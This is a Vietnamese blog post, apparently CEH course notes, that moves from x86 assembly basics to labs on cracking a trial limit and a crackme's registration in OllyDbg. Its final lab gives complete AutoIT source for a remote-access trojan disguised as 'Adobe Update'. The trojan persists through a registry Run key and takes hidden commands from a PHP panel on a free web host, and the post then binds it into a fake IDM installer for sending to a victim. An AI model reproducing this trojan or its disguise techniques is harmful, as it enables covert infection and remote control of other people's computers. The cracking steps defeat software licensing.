---
title: "REVERSE ENGINEERRING"
date: 2020-06-18
category: "CEH"
excerpt: "- Base: EAX, EBX, ECX, EDX, ESI, EDI, EBP, ESP"
cover: "/images/reverse-engineerring-image-220.png"
draft: false
---1. **Gioi Thieu:**

X86:

Regiter:

- **Base**: **EAX, EBX, ECX, EDX, ESI, EDI, EBP, ESP**
- **Instruction**: EIP thanh ghi quan trong nhat, chay con tro
- **Flags**: thanh ghi cờ
- Nhom lenh cpu
- **Gan gia tri:**

**MOV, LEA**

1. **Toan hoc :**

**ADD, SUB, DIV, MUL, INC, DES**

VD: **MOV EAX, 2**

        **ADD EAX, 1**

- **BITS**:

**XOR, OR, NOT, AND**

**XOR EAX, EAX~ MOV EAX, 0**

- **SO SANH:**

**CMP, TEST**

**CMP EAX, 2**

- **NHAY**:

**JMP, JZ/JE, JNZ/JNE, JB**

- **GOI HAM:**

**CALL (=PUSH EIP + JMP)**

- **STACK:**

**PUSH, POP**

**TOOLS: IDA x64BDG, ollybdg, win32disasembler, ....    (giai thuat dich nguoc)**

**LAB1**: Edit crackpdf.com

            **1\. Download + install: crackpdf.com**

            **2. Module 6\\-Inclass-\\Reverse Engineering\\**

                        **ollydbg.zip -> Desktop**

            **3. Open OllyDBG, open: crackpdf.exe**

**3.1 Right-Click (1)/ Search for/All reference text string**

**3.2 Move top: Search for text: your have -> double click**

**3.3 Edit: 32->64**

**3.4 Right-click/ Copy to excutable/ All modification/Copy all/**

            **Close-> Yes: crackpdf2.exe**

Thuc hanh lab: B1

![](/images/reverse-engineerring-image-209.png)

![](/images/reverse-engineerring-image-210.png)

**Net --> net --> install --> finish**

![](/images/reverse-engineerring-image-211.png)

![](/images/reverse-engineerring-image-212.png)

Thuc Hanh: B2 cai tool be khoa.**E:\\- Reverse Engineering -\\ollydbg110**

![](/images/reverse-engineerring-image-213.png)

Chung ta keo tha vao ollybdg110. Khi ta mo cracker len se co thong bao con han 49 lan du tren co so do ta se tien hanh tim thong tin tren va crack pham mem:

![](/images/reverse-engineerring-image-214.png)

![](/images/reverse-engineerring-image-215.png)

![](/images/reverse-engineerring-image-216.png)

![](/images/reverse-engineerring-image-217.png)

![](/images/reverse-engineerring-image-218.png)

![](/images/reverse-engineerring-image-219.png)

![](/images/reverse-engineerring-image-220.png)

![](/images/reverse-engineerring-image-221.png)

![](/images/reverse-engineerring-image-222.png)

![](/images/reverse-engineerring-image-223.png)

![](/images/reverse-engineerring-image-224.png)

![](/images/reverse-engineerring-image-225.png)

![](/images/reverse-engineerring-image-226.png)

![](/images/reverse-engineerring-image-227.png)

Nhu vay chung ta da thanh cong viec sua lai gia tri so lan su dung, tuy bien chung thay cai nao thich hop.

LAB 2: Registry pham mem crackme1. **E:\\- Reverse Engineering -\\Crackme.**

![](/images/reverse-engineerring-image-228.png)

Sau khi dang ky thong tin bi sai phan mem crackme ko chay lan thu hai nua, ng lap trinh da cau hinh nhu vay, chung ta can biet dc crackme luu gia tri dang ky thong tin o dau, ta dung phan mem ProcessMonitor de kiem tra.

**E:\\06. Malware Threats\\- InClass - \\- Sandbox -\\ProcessMonitor**

![](/images/reverse-engineerring-image-229.png)

Ta tien hanh registry be khoa de dang ky . ta chay lai crack me lay thong tin de xin ra ngau nhien de lay ma xor key1 va key 2

![](/images/reverse-engineerring-image-230.png)

![](/images/reverse-engineerring-image-231.png)

![](/images/reverse-engineerring-image-232.png)

![](/images/reverse-engineerring-image-233.png)

Chung ta tim xor giua **key 1** vs **key 2**

![](/images/reverse-engineerring-image-234.png)

![](/images/reverse-engineerring-image-235.png)

![](/images/reverse-engineerring-image-236.png)

![](/images/reverse-engineerring-image-237.png)

Ta se dat ky lai ten nhu cu va key sau khi **xor**.

![](/images/reverse-engineerring-image-238.png)

![](/images/reverse-engineerring-image-239.png)

Sau khi dang ky thanh cong ta mo tat mo lai neu thanh cong se ko co thong bao nua

![](/images/reverse-engineerring-image-240.png)

![](/images/reverse-engineerring-image-241.png)

LAB 3: Tao tool dang nhap tu dong:

**Chuan bi: E:\\Others\\AutoIT**

![](/images/reverse-engineerring-image-242.png)

![](/images/reverse-engineerring-image-243.png)

Viet tool dang nhap tu dong trang **zing.vn** va diem danh nhat nghe.

![](/images/reverse-engineerring-image-244.png)

![](/images/reverse-engineerring-image-245.png)

**run("C:\\Program Files\\Mozilla Firefox\\firefox.exe")**  

**sleep("3000")**

**Send("!d")**

**Sleep(1000)**

**Send("http://login.me.zing.vn{enter}")**

**Sleep(1000)**

**send(" username{tab}")**

**Send(" pass{enter}")**

![](/images/reverse-engineerring-image-246.png)

![](/images/reverse-engineerring-image-247.png)

Sau khi code va test thanh cong chung ta phai doi doi .au3 va icon di. Vi may tinh phai chay file .exe, o day chung ta cai pham mem len  moi doc duoc.

**E:\\06. Malware Threats\\- InClass -\\iconsext.exe**

![](/images/reverse-engineerring-image-248.png)

Nhu vay chung ta da code dang nhap tu dong dc. Can nghien cuu code them

![](/images/reverse-engineerring-image-249.png)

![](/images/reverse-engineerring-image-250.png)

![](/images/reverse-engineerring-image-251.png)

Ta se doi .auto login zing thanh auto login zing.exe

![](/images/reverse-engineerring-image-252.png)

![](/images/reverse-engineerring-image-253.png)

Nhu vay bay h chung ta lay file qua may khac thu nhe.

![](/images/reverse-engineerring-image-254.png)

LAB 4: TAO TROJAN:

- **Chuan bi: hostting,**
- **E:\\Others\\AutoIT**
- **Dang ky host free**
- [**https://www.000webhost.com**](https://www.000webhost.com)
- [**nguoibian281.000webhostapp.com**](https://nguoibian281.000webhostapp.com/)

**thuc hanh lam lab:**

**Sau khi ta dang ky hostting thanh cong , ta mo autoIT ta ra file de up len hostting .**

![](/images/reverse-engineerring-image-255.png)

![](/images/reverse-engineerring-image-256.png)

**File 1 :chung ta dat ten la adobe va co duoi la au3 “adobe.au3”. day la file trojan de gui cho victim.**

**#include <inet.au3>**

**#NoTrayIcon**

**$txt = "http://nguoibian281.000webhostapp.com/lenh.txt"**

**$old = ""**

**InetGet("http://nguoibian281.000webhostapp.com/adobe.au3", @WindowsDir & "\\aupdate.exe")**

**Sleep(20000)**

**RegWrite("HKEY\_LOCAL\_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", "Adobe Update", "REG\_SZ", @WindowsDir & "\\aupdate.exe")**

**While (1)**

                **$new = \_inetgetsource($txt)**

                **If $new <> $old Then**

                                **$cmd = StringSplit($new, " ")**

                                **Switch $cmd\[1\]**

                                                **Case "1"**

                                                                **Run($cmd\[2\])**

                                                **Case "1+"**

                                                                **Run($cmd\[2\], "", @SW\_HIDE)**

                                                **Case "2"**

                                                                **InetGet($cmd\[2\], $cmd\[3\], 0, 1)**

                                                **Case "3"**

                                                                **Run("TASKKILL /F /IM " & $cmd\[2\] & ".exe", "", @SW\_HIDE)**

                                                **Case "4"**

                                                                **Run("shutdown -t0")**

                                **EndSwitch**

                                **$old = $new**

                **EndIf**

                **Sleep(5000)**

**WEnd**

![](/images/reverse-engineerring-image-257.png)

![](/images/reverse-engineerring-image-258.png)

Sau khi code chung save as lai va Convert sau “**adobe.exe**”

![](/images/reverse-engineerring-image-259.png)

Tiep theo tao ra 3 file de xu ly lenh.

**File 2 : dat ten “xulilenh.php”**

**<?php**

**$lenh=$\_POST\['lenh'\];**

**$f=fopen("lenh.txt","w");**

**fwrite($f,"$lenh");**

**fclose($f);**

**?>**

**<script>**

**location.href="http://nguoibian281.000webhostapp.com/lenh.htm";**

**</script>**

![](/images/reverse-engineerring-image-260.png)

**File 3: dat ten file “lenh.htm” (file nay de thuc thi lenh tren trinh duyet)**

**<form action=xulilenh.php method=POST>**

**<input name=lenh>**

**<input type=submit value=Send>**

**</form>**

![](/images/reverse-engineerring-image-261.png)

**File 4: file nay dat ten la “lenh.txt” file nay de trong va cho quyen write tren hosting**.

![](/images/reverse-engineerring-image-262.png)

![](/images/reverse-engineerring-image-263.png)

Cuoi cung ta upload tat ca cac file len hosting. Va gui file”**adobe.exe**”cho victim, khi victim chay file do hacker gui tren may hacker vao trinh duyet :

![](/images/reverse-engineerring-image-264.png)

![](/images/reverse-engineerring-image-265.png)

**LAB: huong dan dong goi file “adobe.exe” vao 1 file setup khac “idm.exe”**

![](/images/reverse-engineerring-image-266.png)

![](/images/reverse-engineerring-image-267.png)

![](/images/reverse-engineerring-image-268.png)

![](/images/reverse-engineerring-image-269.png)

![](/images/reverse-engineerring-image-270.png)

![](/images/reverse-engineerring-image-271.png)

![](/images/reverse-engineerring-image-272.png)

**Chung ta can tao giong icon IDM**

**E:\\06. Malware Threats\\- InClass -\\iconsext.zip**

![](/images/reverse-engineerring-image-273.png)

![](/images/reverse-engineerring-image-274.png)

![](/images/reverse-engineerring-image-275.png)

![](/images/reverse-engineerring-image-276.png)

**Sau khi tao xong icon ta quay lai winrar.**

![](/images/reverse-engineerring-image-277.png)

![](/images/reverse-engineerring-image-278.png)

![](/images/reverse-engineerring-image-279.png)

![](/images/reverse-engineerring-image-280.png)

![](/images/reverse-engineerring-image-281.png)

Nhu vay ta da dinh kem file “adobe.exe” vao file IDM.exe . ta chay va kiem tra lai

![](/images/reverse-engineerring-image-282.png)

![](/images/reverse-engineerring-image-283.png)

E:\\06. Malware Threats\\- InClass - \\- Sandbox -\\process monitor

![](/images/reverse-engineerring-image-284.png)

![](/images/reverse-engineerring-image-285.png)

![](/images/reverse-engineerring-image-286.png)

![](/images/reverse-engineerring-image-287.png)

![](/images/reverse-engineerring-image-288.png)

![](/images/reverse-engineerring-image-289.png)

![](/images/reverse-engineerring-image-290.png)

Ta kiem ta file co nhiem virus.

![](/images/reverse-engineerring-image-291.png)

![](/images/reverse-engineerring-image-292.png)

Nhu vay ta thay mot so phan mem dat biet la BitDefender phat hien ra co trojan.
